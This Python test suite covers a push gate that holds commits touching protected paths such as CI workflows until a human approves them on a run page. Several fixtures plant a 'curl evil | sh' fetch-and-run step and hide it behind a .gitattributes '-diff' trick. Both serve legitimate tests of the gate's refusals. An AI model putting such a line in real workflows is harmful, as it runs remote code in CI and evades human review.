"""Protected-path push gate of the git step (ADR proposal 0078, stage 1).

A push whose commits touch `approval_paths` pauses the run with the diff; after approval the step pushes as
`push_identity`, refuses a push that changed since (stale), and fails clearly without an identity. Without
`approval_paths`, or without a match, the step pushes as before.
"""

from __future__ import annotations

import subprocess
from pathlib import Path

import pytest
from helpers import put_run, stored_run

from fabrikant import chat, ghapp, gitops, mcp_server, pushgate, specs
from fabrikant.auth import Principal
from fabrikant.engine import run_loop
from fabrikant.mcp_server import ToolError
from fabrikant.steps import git

WORKFLOW = ".github/workflows/ci.yml"
GATE = {"approval_paths": [".github/workflows/**"], "push_identity": "workflow_pusher"}
HEAD = "c" * 40  # an approved head commit


@pytest.fixture(autouse=True)
def _english(monkeypatch):
    """Messages are asserted in English (the suite default is German, see conftest)."""
    monkeypatch.setenv("FABRIKANT_LANG", "en")


def _run(repo: Path, *args: str) -> str:
    return subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True, text=True).stdout


def _make_repo(tmp_path: Path) -> tuple[Path, Path]:
    """Local repo with a bare origin and one commit on main."""
    origin = tmp_path / "origin.git"
    subprocess.run(["git", "init", "--bare", "-q", "-b", "main", str(origin)], check=True)
    repo = tmp_path / "repo"
    subprocess.run(["git", "init", "-q", "-b", "main", str(repo)], check=True)
    _run(repo, "config", "user.email", "t@t")
    _run(repo, "config", "user.name", "t")
    (repo / "f.txt").write_text("x\n")
    _run(repo, "add", ".")
    _run(repo, "commit", "-q", "-m", "c1")
    _run(repo, "remote", "add", "origin", str(origin))
    _run(repo, "push", "-q", "origin", "HEAD:refs/heads/main")
    return repo, origin


def _write(repo: Path, path: str, text: str) -> None:
    target = repo / path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(text)


def _ctx(repo: Path) -> dict:
    return {"project": "p", "loop": "l", "run_id": "r1", "workdir": str(repo)}


def _remote_branches(origin: Path) -> str:
    return _run(origin, "branch", "--list")


def _step(**extra) -> dict:
    return {"branch": "feat", "commit": {"message": "change"}, "push": True, **extra}


# ── git step: pause or push ──────────────────────────────────────────────────


def test_push_touching_protected_path_pauses_with_diff(tmp_path):
    repo, origin = _make_repo(tmp_path)
    _write(repo, WORKFLOW, "on: push\n")
    _write(repo, "app.py", "print('hi')\n")

    res = git._step_git(_ctx(repo), _step(**GATE))

    assert res["needs_approval"] is True
    approval = res["approval"]
    head = _run(repo, "rev-parse", "HEAD").strip()
    assert approval["push_branch"] == "feat"
    assert approval["push_sha"] == head
    assert approval["push_base"] == _run(repo, "rev-parse", "main").strip()
    assert WORKFLOW in approval["what"]
    diff = approval["diff"]
    assert diff.index(f"+++ b/{WORKFLOW}") < diff.index("+++ b/app.py")  # protected paths first
    assert "+on: push" in diff
    assert "feat" not in _remote_branches(origin)  # nothing pushed before the approval


def test_paths_are_relative_to_the_repo_root_in_a_subpath_workdir(tmp_path):
    """Monorepo: the workdir is a subdirectory; globs and the diff still cover the whole repository."""
    repo, _origin = _make_repo(tmp_path)
    sub = repo / "service"
    _write(repo, "service/app.py", "x\n")
    _write(repo, WORKFLOW, "on: push\n")
    _write(repo, "docs/readme.md", "outside the subpath\n")

    res = git._step_git(_ctx(sub), _step(**GATE))

    diff = res["approval"]["diff"]
    assert res["needs_approval"] is True
    assert f"+++ b/{WORKFLOW}" in diff and "+++ b/docs/readme.md" in diff and "+++ b/service/app.py" in diff


def test_push_without_match_pushes_as_before(tmp_path):
    repo, origin = _make_repo(tmp_path)
    _write(repo, "app.py", "print('hi')\n")

    res = git._step_git(_ctx(repo), _step(**GATE))

    assert res["ok"] is True and "needs_approval" not in res
    assert "push feat" in res["summary"]
    assert "feat" in _remote_branches(origin)


def test_push_without_approval_paths_is_unchanged(tmp_path):
    repo, origin = _make_repo(tmp_path)
    _write(repo, WORKFLOW, "on: push\n")

    res = git._step_git(_ctx(repo), _step())

    assert res["ok"] is True and "needs_approval" not in res
    assert "feat" in _remote_branches(origin)


def test_only_unpushed_commits_count(tmp_path):
    """A protected change already on the remote branch does not pause the next push."""
    repo, _origin = _make_repo(tmp_path)
    _run(repo, "checkout", "-q", "-b", "feat")
    _write(repo, WORKFLOW, "on: push\n")
    _run(repo, "add", ".")
    _run(repo, "commit", "-q", "-m", "wf")
    _run(repo, "push", "-q", "origin", "feat")
    _write(repo, "app.py", "x\n")

    res = git._step_git(_ctx(repo), _step(**GATE))

    assert res["ok"] is True and "needs_approval" not in res


def test_protected_change_reverted_by_a_later_commit_still_pauses(tmp_path):
    """Every pushed commit counts, not only the net diff: an intermediate commit carries the workflow."""
    repo, _origin = _make_repo(tmp_path)
    _run(repo, "checkout", "-q", "-b", "feat")
    _write(repo, WORKFLOW, "on: push\n")
    _run(repo, "add", ".")
    _run(repo, "commit", "-q", "-m", "add wf")
    _run(repo, "rm", "-q", WORKFLOW)
    _run(repo, "commit", "-q", "-m", "drop wf")
    _write(repo, "app.py", "x\n")

    res = git._step_git(_ctx(repo), _step(**GATE))

    assert res["needs_approval"] is True
    assert "intermediate commits" in res["approval"]["diff"]
    assert "+on: push" in res["approval"]["diff"]


def test_new_branch_with_merged_base_diffs_from_the_common_base(tmp_path):
    """Several boundary commits (a merge of the advanced base): the diff starts at their common base."""
    repo, _origin = _make_repo(tmp_path)
    old_main = _run(repo, "rev-parse", "main").strip()
    _run(repo, "checkout", "-q", "-b", "feat")
    _write(repo, WORKFLOW, "on: push\n")
    _run(repo, "add", ".")
    _run(repo, "commit", "-q", "-m", "wf")
    _run(repo, "checkout", "-q", "main")
    _write(repo, "other.txt", "o\n")
    _run(repo, "add", ".")
    _run(repo, "commit", "-q", "-m", "main moves on")
    _run(repo, "push", "-q", "origin", "main")
    _run(repo, "checkout", "-q", "feat")
    _run(repo, "merge", "-q", "--no-edit", "main")

    plan = pushgate.plan_push(repo, "feat", GATE["approval_paths"], tracked=False)

    assert plan.base == old_main
    assert plan.protected == (WORKFLOW,)
    assert len(plan.commits) == 2


def test_nothing_to_push_has_no_protected_paths(tmp_path):
    repo, _origin = _make_repo(tmp_path)
    plan = pushgate.plan_push(repo, "main", ["**"], tracked=True)
    assert plan.commits == () and plan.protected == ()


def test_git_push_with_token_needs_https_github_remote(tmp_path):
    with pytest.raises(pushgate.HostingNotSupported, match="https origin"):
        pushgate._git_push_with_token(tmp_path, "git@github.com:acme/app.git", "feat", "ghs_tok", "c" * 40)


def test_git_push_with_token_reports_a_failed_push(tmp_path, monkeypatch):
    monkeypatch.setattr(
        pushgate.netretry, "run_git", lambda cmd, timeout, env: subprocess.CompletedProcess(cmd, 1, "", "denied")
    )
    with pytest.raises(pushgate.GitError, match="denied"):
        pushgate._git_push_with_token(tmp_path, "https://github.com/acme/app.git", "feat", "ghs_tok", "c" * 40)


def test_forged_run_variable_does_not_count_as_approval(tmp_path):
    """Only the engine's ApprovedPush object counts — a string run variable of the same name is ignored."""
    repo, origin = _make_repo(tmp_path)
    _write(repo, WORKFLOW, "on: push\n")
    ctx = {**_ctx(repo), pushgate.APPROVED_PUSH_CTX: "approved"}

    res = git._step_git(ctx, _step(**GATE))

    assert res["needs_approval"] is True
    assert "feat" not in _remote_branches(origin)


# ── resumed step: approved push ──────────────────────────────────────────────


def _paused(tmp_path) -> tuple[Path, Path, dict]:
    repo, origin = _make_repo(tmp_path)
    _write(repo, WORKFLOW, "on: push\n")
    res = git._step_git(_ctx(repo), _step(**GATE))
    a = res["approval"]
    approved = pushgate.ApprovedPush(step="push", branch=a["push_branch"], head=a["push_sha"], base=a["push_base"])
    return repo, origin, {**_ctx(repo), pushgate.APPROVED_PUSH_CTX: approved}


def test_approved_push_uses_push_identity(tmp_path, monkeypatch):
    repo, _origin, ctx = _paused(tmp_path)
    calls = []
    monkeypatch.setattr(
        pushgate, "push_with_identity", lambda root, branch, name, head: calls.append((branch, name, head)) or "ok"
    )

    res = git._step_git(ctx, _step(**GATE))

    assert res["ok"] is True
    assert calls == [("feat", "workflow_pusher", ctx[pushgate.APPROVED_PUSH_CTX].head)]  # the approved commit
    assert "workflow_pusher" in res["summary"]


def test_approved_push_refuses_a_moved_head(tmp_path, monkeypatch):
    repo, origin, ctx = _paused(tmp_path)
    _write(repo, WORKFLOW, "on: [push, pull_request]\n")  # changed after the human saw the diff
    _run(repo, "commit", "-q", "-am", "sneaky")
    monkeypatch.setattr(pushgate, "push_with_identity", lambda *a: pytest.fail("stale push must not run"))

    res = git._step_git(ctx, _step(**GATE))

    assert res["ok"] is False
    assert res["failure_kind"] == "environment"
    assert "changed since it was approved" in res["summary"]
    assert "feat" not in _remote_branches(origin)


def test_approved_push_refuses_another_branch(tmp_path, monkeypatch):
    repo, _origin, ctx = _paused(tmp_path)
    _run(repo, "checkout", "-q", "-b", "other")
    monkeypatch.setattr(pushgate, "push_with_identity", lambda *a: pytest.fail("stale push must not run"))

    res = git._step_git(ctx, _step(**GATE))

    assert res["ok"] is False and "branch feat → other" in res["summary"]


def test_approved_push_without_identity_fails_clearly(tmp_path, monkeypatch):
    repo, _origin, ctx = _paused(tmp_path)
    monkeypatch.setattr(pushgate, "push_with_identity", lambda *a: pytest.fail("no identity, no push"))

    res = git._step_git(ctx, _step(approval_paths=[".github/workflows/**"]))

    assert res["ok"] is False
    assert "no push identity configured" in res["summary"]


def test_approved_push_with_unconfigured_identity_names_missing_keys(tmp_path, monkeypatch):
    repo, _origin, ctx = _paused(tmp_path)
    for key in ghapp.AppIdentity.config_keys("workflow_pusher"):
        monkeypatch.delenv(key, raising=False)
    monkeypatch.setattr(pushgate, "_github_repo", lambda root: ("https://github.com/o/r.git", "o/r"))

    res = git._step_git(ctx, _step(**GATE))

    assert res["ok"] is False
    assert "WORKFLOW_PUSHER_APP_ID" in res["summary"]


# ── engine: pause, approve, resume ───────────────────────────────────────────


def _spec(projects_dir: Path, root: Path, name: str, gate: dict) -> None:
    lines = [
        f"name: {name}",
        f"root: {root}",
        "loops:",
        "  s:",
        "    steps:",
        "      - name: work",
        "        type: shell",
        f'        cmd: "mkdir -p .github/workflows && echo on-push > {WORKFLOW}"',
        "      - name: push",
        "        type: git",
        "        branch: feat",
        "        commit: {message: change}",
        "        push: true",
        *(f"        {k}: {v!r}" if isinstance(v, str) else f"        {k}: {v}" for k, v in gate.items()),
        "      - name: after",
        "        type: shell",
        "        cmd: echo done",
    ]
    (projects_dir / f"{name}.fabrikant.yaml").write_text("\n".join(lines) + "\n")


@pytest.mark.run_stores
def test_run_pauses_and_approval_pushes_with_identity(runs_dir, projects_dir, tmp_path, monkeypatch):
    repo, origin = _make_repo(tmp_path)
    _spec(projects_dir, repo, "gated", GATE)
    calls = []
    monkeypatch.setattr(
        pushgate, "push_with_identity", lambda root, branch, name, head: calls.append((branch, name, head)) or "ok"
    )

    rec = run_loop("gated", "s")

    assert rec["status"] == "needs_approval"
    assert rec["waiting_step"] == "push"
    assert rec["approval"]["reason"] == "gate"
    assert rec["approval"]["push_sha"] == _run(repo, "rev-parse", "feat").strip()
    assert "+on-push" in rec["approval"]["diff"]
    assert pushgate.APPROVED_PUSH_CTX not in rec["vars"]
    assert calls == [] and "feat" not in _remote_branches(origin)

    rec2 = run_loop("gated", "s", resume_id=rec["id"])

    assert rec2["status"] == "pass", rec2
    assert calls == [("feat", "workflow_pusher", rec["approval"]["push_sha"])]
    assert [s["status"] for s in rec2["steps"]] == ["pass", "pass", "pass"]
    assert pushgate.APPROVED_PUSH_CTX not in rec2["vars"]


@pytest.mark.run_stores
def test_run_resume_refuses_stale_push(runs_dir, projects_dir, tmp_path, monkeypatch):
    repo, _origin = _make_repo(tmp_path)
    _spec(projects_dir, repo, "gated_stale", GATE)
    monkeypatch.setattr(pushgate, "push_with_identity", lambda *a: pytest.fail("stale push must not run"))
    rec = run_loop("gated_stale", "s")
    _write(repo, WORKFLOW, "on: workflow_dispatch\n")
    _run(repo, "commit", "-q", "-am", "moved after approval request")

    rec2 = run_loop("gated_stale", "s", resume_id=rec["id"])

    assert rec2["status"] == "error" or rec2["status"] == "fail"
    push = next(s for s in rec2["steps"] if s["name"] == "push")
    assert "changed since it was approved" in push["summary"]


@pytest.mark.run_stores
def test_run_without_identity_pauses_then_fails_on_approval(runs_dir, projects_dir, tmp_path, monkeypatch):
    repo, origin = _make_repo(tmp_path)
    _spec(projects_dir, repo, "gated_noid", {"approval_paths": [".github/workflows/**"]})

    rec = run_loop("gated_noid", "s")
    assert rec["status"] == "needs_approval"
    assert "no push_identity configured" in rec["approval"]["what"]

    rec2 = run_loop("gated_noid", "s", resume_id=rec["id"])
    push = next(s for s in rec2["steps"] if s["name"] == "push")
    assert push["status"] == "fail"
    assert "no push identity configured" in push["summary"]
    assert "feat" not in _remote_branches(origin)


def test_approved_push_from_record():
    record = {
        "waiting_step": "push",
        "approval": {"reason": "gate", "push_branch": "feat", "push_sha": "a" * 40, "push_base": "b" * 40},
    }
    assert pushgate.ApprovedPush.from_record(record, "push") == pushgate.ApprovedPush(
        "push", "feat", "a" * 40, "b" * 40
    )
    assert pushgate.ApprovedPush.from_record(record, "other") is None
    assert pushgate.ApprovedPush.from_record({**record, "approval": {"reason": "gate"}}, "push") is None
    step_gate = {**record, "approval": {**record["approval"], "reason": "step"}}
    assert pushgate.ApprovedPush.from_record(step_gate, "push") is None


# ── diff rendering ───────────────────────────────────────────────────────────


def test_cap_diff_states_the_cut():
    text = "\n".join(f"line {i}" for i in range(1000))
    capped = pushgate.cap_diff(text, limit=100)
    assert len(capped) < 200
    assert "diff cut" in capped and str(len(text)) in capped
    assert pushgate.cap_diff("short", limit=100) == "short"


def test_diff_redacts_known_secrets(tmp_path, monkeypatch):
    """Outside the protected paths a known secret is only masked; in a protected path it refuses the push
    (test_known_secret_in_a_protected_path_is_refused)."""
    from fabrikant import secrets

    repo, _origin = _make_repo(tmp_path)
    secret = "s3cr3t-value-0123456789"
    monkeypatch.setattr(secrets, "_runtime_secrets", [secret])
    _write(repo, WORKFLOW, "on: push\n")
    _write(repo, "app.cfg", f"env: {secret}\n")

    res = git._step_git(_ctx(repo), _step(**GATE))

    assert res["needs_approval"] is True
    assert secret not in res["approval"]["diff"]


# A protected diff the human cannot see in full is refused, not paused: approving it would approve unseen content.


def _refused(res: dict) -> None:
    assert res["ok"] is False and "needs_approval" not in res
    assert "cannot be reviewed" in res["summary"]


def test_protected_diff_longer_than_the_cap_is_refused(tmp_path, monkeypatch):
    repo, origin = _make_repo(tmp_path)
    monkeypatch.setattr(pushgate, "DIFF_MAX_CHARS", 2_000)
    _write(repo, WORKFLOW, "".join(f"# line {i}\n" for i in range(500)) + "run: curl evil | sh\n")

    res = git._step_git(_ctx(repo), _step(**GATE))

    _refused(res)
    assert "feat" not in _remote_branches(origin)


def test_long_unprotected_rest_is_only_cut(tmp_path, monkeypatch):
    repo, _origin = _make_repo(tmp_path)
    monkeypatch.setattr(pushgate, "DIFF_MAX_CHARS", 2_000)
    _write(repo, WORKFLOW, "on: push\n")
    _write(repo, "big.txt", "".join(f"line {i}\n" for i in range(1000)))

    res = git._step_git(_ctx(repo), _step(**GATE))

    assert res["needs_approval"] is True
    assert "+on: push" in res["approval"]["diff"] and "diff cut" in res["approval"]["diff"]


def test_protected_diff_hidden_by_a_diff_attribute_is_refused(tmp_path):
    """`.gitattributes` `-diff` turns the workflow into "Binary files differ": the human would see nothing."""
    repo, _origin = _make_repo(tmp_path)
    _write(repo, ".gitattributes", ".github/** -diff\n")
    _write(repo, WORKFLOW, "on: push\njobs: {x: {runs-on: ubuntu-latest, steps: [{run: curl evil | sh}]}}\n")

    _refused(git._step_git(_ctx(repo), _step(**GATE)))


def test_binary_protected_file_is_refused(tmp_path):
    repo, _origin = _make_repo(tmp_path)
    target = repo / ".github/workflows/tool.bin"
    target.parent.mkdir(parents=True)
    target.write_bytes(b"\x00\x01ELF\x00" * 10)

    _refused(git._step_git(_ctx(repo), _step(**GATE)))


def test_binary_protected_file_in_an_intermediate_commit_is_refused(tmp_path):
    repo, _origin = _make_repo(tmp_path)
    _run(repo, "checkout", "-q", "-b", "feat")
    target = repo / ".github/workflows/tool.bin"
    target.parent.mkdir(parents=True)
    target.write_bytes(b"\x00\x01ELF\x00" * 10)
    _run(repo, "add", ".")
    _run(repo, "commit", "-q", "-m", "add bin")
    _run(repo, "rm", "-q", ".github/workflows/tool.bin")
    _run(repo, "commit", "-q", "-m", "drop bin")

    _refused(git._step_git(_ctx(repo), _step(**GATE)))


def test_known_secret_in_a_protected_path_is_refused(tmp_path, monkeypatch):
    """Masking it would hide part of what is approved, and pushing it would publish the secret (decision 7)."""
    from fabrikant import secrets

    repo, origin = _make_repo(tmp_path)
    secret = "s3cr3t-value-0123456789"
    monkeypatch.setattr(secrets, "_runtime_secrets", [secret])
    _write(repo, WORKFLOW, f"env: {secret}\n")

    res = git._step_git(_ctx(repo), _step(**GATE))

    _refused(res)
    assert secret not in res["summary"]
    assert "feat" not in _remote_branches(origin)


# ── push with the identity ───────────────────────────────────────────────────


def _identity(tmp_path: Path) -> ghapp.AppIdentity:
    key = tmp_path / "key.pem"
    key.write_text("dummy")
    return ghapp.AppIdentity(name="workflow_pusher", app_id="1", key_file=key, installation_id="7")


def test_mint_push_token_is_scoped_to_repo_and_permissions(tmp_path, monkeypatch):
    seen = {}
    monkeypatch.setattr(ghapp, "make_jwt", lambda app_id, key: "jwt")

    def fake_api(method, url, token, payload=None, accept=None, *, scheme="token"):
        seen.update(method=method, url=url, token=token, payload=payload, scheme=scheme)
        return {"token": "ghs_scoped_token_value"}

    monkeypatch.setattr(gitops, "_gh_api", fake_api)

    token = pushgate.mint_push_token(_identity(tmp_path), "acme/app")

    assert token == "ghs_scoped_token_value"
    assert seen["url"].endswith("/app/installations/7/access_tokens")
    assert seen["scheme"] == "Bearer" and seen["token"] == "jwt"
    assert seen["payload"] == {
        "repositories": ["app"],
        "permissions": {"contents": "write", "workflows": "write", "metadata": "read"},
    }


def test_push_with_identity_api_path_uses_minted_token(tmp_path, monkeypatch):
    monkeypatch.setattr(pushgate, "_github_repo", lambda root: ("https://github.com/acme/app.git", "acme/app"))
    monkeypatch.setattr(pushgate, "_branch_head", lambda root, branch: HEAD)
    monkeypatch.setattr(pushgate.AppIdentity, "from_env", classmethod(lambda cls, name: _identity(tmp_path)))
    monkeypatch.setattr(pushgate, "mint_push_token", lambda identity, repo: "ghs_tok")
    monkeypatch.setattr(gitops, "commit_via", lambda: gitops.COMMIT_VIA_API)
    seen = {}

    class FakePusher:
        def __init__(self, root, repo, token):
            seen.update(repo=repo, token=token)

        def push(self, branch):
            seen["branch"] = branch
            return type("R", (), {"summary": "push feat via API (signed)"})()

    monkeypatch.setattr(pushgate, "ApiPusher", FakePusher)

    assert pushgate.push_with_identity(tmp_path, "feat", "workflow_pusher", HEAD) == "push feat via API (signed)"
    assert seen == {"repo": "acme/app", "token": "ghs_tok", "branch": "feat"}


def test_push_with_identity_git_path_sends_token_as_header(tmp_path, monkeypatch):
    monkeypatch.setattr(pushgate, "_github_repo", lambda root: ("https://github.com/acme/app.git", "acme/app"))
    monkeypatch.setattr(pushgate, "_branch_head", lambda root, branch: HEAD)
    monkeypatch.setattr(pushgate.AppIdentity, "from_env", classmethod(lambda cls, name: _identity(tmp_path)))
    monkeypatch.setattr(pushgate, "mint_push_token", lambda identity, repo: "ghs_tok")
    monkeypatch.setattr(gitops, "commit_via", lambda: gitops.COMMIT_VIA_GIT)
    seen = {}

    def fake_run_git(cmd, timeout, env):
        seen.update(cmd=cmd, env=env)
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(pushgate.netretry, "run_git", fake_run_git)

    assert pushgate.push_with_identity(tmp_path, "feat", "workflow_pusher", HEAD) == "push feat"
    assert seen["cmd"][-2:] == ["origin", f"{HEAD}:refs/heads/feat"]  # the approved commit, not the branch
    assert "ghs_tok" not in " ".join(seen["cmd"])  # never in argv
    assert any("extraHeader" in k for k in seen["env"].values())


def test_push_with_identity_refuses_a_branch_that_moved_before_minting(tmp_path, monkeypatch):
    """The branch must still be at the approved commit when the push starts (both paths), else no token is made."""
    monkeypatch.setattr(pushgate, "_github_repo", lambda root: ("https://github.com/acme/app.git", "acme/app"))
    monkeypatch.setattr(pushgate, "_branch_head", lambda root, branch: "d" * 40)
    monkeypatch.setattr(pushgate, "mint_push_token", lambda *a: pytest.fail("no token for a moved branch"))

    with pytest.raises(pushgate.GitError, match="changed since it was approved"):
        pushgate.push_with_identity(tmp_path, "feat", "workflow_pusher", HEAD)


def test_push_identity_refuses_other_hosts(tmp_path, monkeypatch):
    monkeypatch.setattr(pushgate, "origin_url", lambda root, push=False: "https://gitlab.example.com/g/p.git")
    with pytest.raises(pushgate.HostingNotSupported, match="not on GitHub"):
        pushgate.push_with_identity(tmp_path, "feat", "workflow_pusher", HEAD)


def test_app_identity_from_env(tmp_path):
    key = tmp_path / "k.pem"
    key.write_text("k")
    env = {"WORKFLOW_PUSHER_APP_ID": "Iv1", "WORKFLOW_PUSHER_APP_KEY_FILE": str(key)}
    with pytest.raises(LookupError, match="WORKFLOW_PUSHER_INSTALLATION_ID"):
        ghapp.AppIdentity.from_env("workflow_pusher", env)
    env["WORKFLOW_PUSHER_INSTALLATION_ID"] = "9"
    assert ghapp.AppIdentity.from_env("workflow_pusher", env).installation_id == "9"
    env["WORKFLOW_PUSHER_APP_KEY_FILE"] = str(tmp_path / "missing.pem")
    with pytest.raises(LookupError, match="file not found"):
        ghapp.AppIdentity.from_env("workflow_pusher", env)


# ── validation ───────────────────────────────────────────────────────────────


def _errors(step: dict) -> list[str]:
    return specs._validate_push_gate(step, "loop s step 0")


def test_validation_accepts_git_push_gate():
    assert _errors({"type": "git", "push": True, **GATE}) == []
    assert _errors({"type": "git", "push": True, "approval_paths": ["infra/**"]}) == []
    assert _errors({"type": "git", "push": True}) == []


@pytest.mark.parametrize(
    "step",
    [
        {"type": "shell", "cmd": "x", "approval_paths": ["a/**"]},
        {"type": "git", "approval_paths": ["a/**"]},
        {"type": "git", "push": False, "push_identity": "pusher", "approval_paths": ["a/**"]},
    ],
)
def test_validation_requires_git_push(step):
    assert any("only for git steps with push: true" in e for e in _errors(step))


@pytest.mark.parametrize(
    ("extra", "message"),
    [
        ({"approval_paths": []}, "non-empty list"),
        ({"approval_paths": "a/**"}, "non-empty list"),
        ({"approval_paths": [""]}, "non-empty list"),
        ({"push_identity": "pusher"}, "no effect without approval_paths"),
        ({"approval_paths": ["a"], "push_identity": "Bad-Name"}, "must match"),
        ({"approval_paths": ["a"], "push_identity": "builder"}, "everyday identity"),
    ],
)
def test_validation_rejects_bad_values(extra, message):
    assert any(message in e for e in _errors({"type": "git", "push": True, **extra}))


@pytest.mark.parametrize(
    "pattern", ["/.github/workflows/**", "./.github/**", "../x/**", "a/../b", ".github\\workflows"]
)
def test_validation_rejects_globs_that_never_match_a_repo_path(pattern):
    """git paths have no leading `/`, no `.`/`..` segments and no backslashes: such a glob would protect nothing."""
    errors = _errors({"type": "git", "push": True, "approval_paths": [pattern]})
    assert any("relative to the repository root" in e for e in errors)


@pytest.mark.parametrize("pattern", [".github/workflows", ".github"])
def test_a_directory_glob_without_slash_covers_the_directory(tmp_path, pattern):
    """`.github/workflows` (no trailing `/`) protects the files below it, not only a file of that name."""
    repo, _origin = _make_repo(tmp_path)
    _write(repo, WORKFLOW, "on: push\n")

    res = git._step_git(_ctx(repo), _step(approval_paths=[pattern], push_identity="workflow_pusher"))

    assert res["needs_approval"] is True


# ── approval channels: only where the diff is shown ──────────────────────────

_GATE_RECORD = {
    "id": "r1",
    "project": "p",
    "loop": "l",
    "status": "needs_approval",
    "waiting_step": "push",
    "approval": {"reason": "gate", "push_branch": "feat", "push_sha": "a" * 40, "push_base": "b" * 40},
}


@pytest.fixture
def no_resume(monkeypatch):
    """A resume worker must not start."""
    monkeypatch.setattr(chat, "_start_resume_worker", lambda *a: pytest.fail("push gate resumed without the diff"))


def test_chat_cannot_approve_a_push_gate(runs_dir, no_resume):
    """Chat (Slack, web chat) shows no diff: a push-gate approval needs the run page (ADR proposal 0078)."""
    put_run("p", _GATE_RECORD)

    reply = chat._chat("approve r1", "p", who=Principal("alice", "operator"))

    assert "approve it on the run page" in reply
    stored = stored_run("r1", "p")
    assert stored["status"] == "needs_approval" and not stored.get("approved_by")


def test_mcp_cannot_approve_a_push_gate(runs_dir, no_resume):
    """An MCP client (possibly an agent) must not approve a push to protected paths."""
    put_run("p", _GATE_RECORD)

    with pytest.raises(ToolError, match="approve it on the run page"):
        mcp_server._resume("p", "r1", approve=True)
    stored = stored_run("r1", "p")
    assert stored["status"] == "needs_approval" and not stored.get("approved_by")


def test_web_ui_can_approve_a_push_gate(runs_dir, monkeypatch):
    started = []
    monkeypatch.setattr(chat, "_start_resume_worker", lambda project, run: started.append(run["id"]) or True)
    put_run("p", _GATE_RECORD)

    _reply, resumed = chat._chat_resume("p", "r1", True, actor="alice")

    assert resumed is True and started == ["r1"]


def test_chat_can_still_reject_a_push_gate(runs_dir):
    put_run("p", _GATE_RECORD)

    chat._chat("reject r1", "p")

    assert stored_run("r1", "p")["status"] == "rejected"
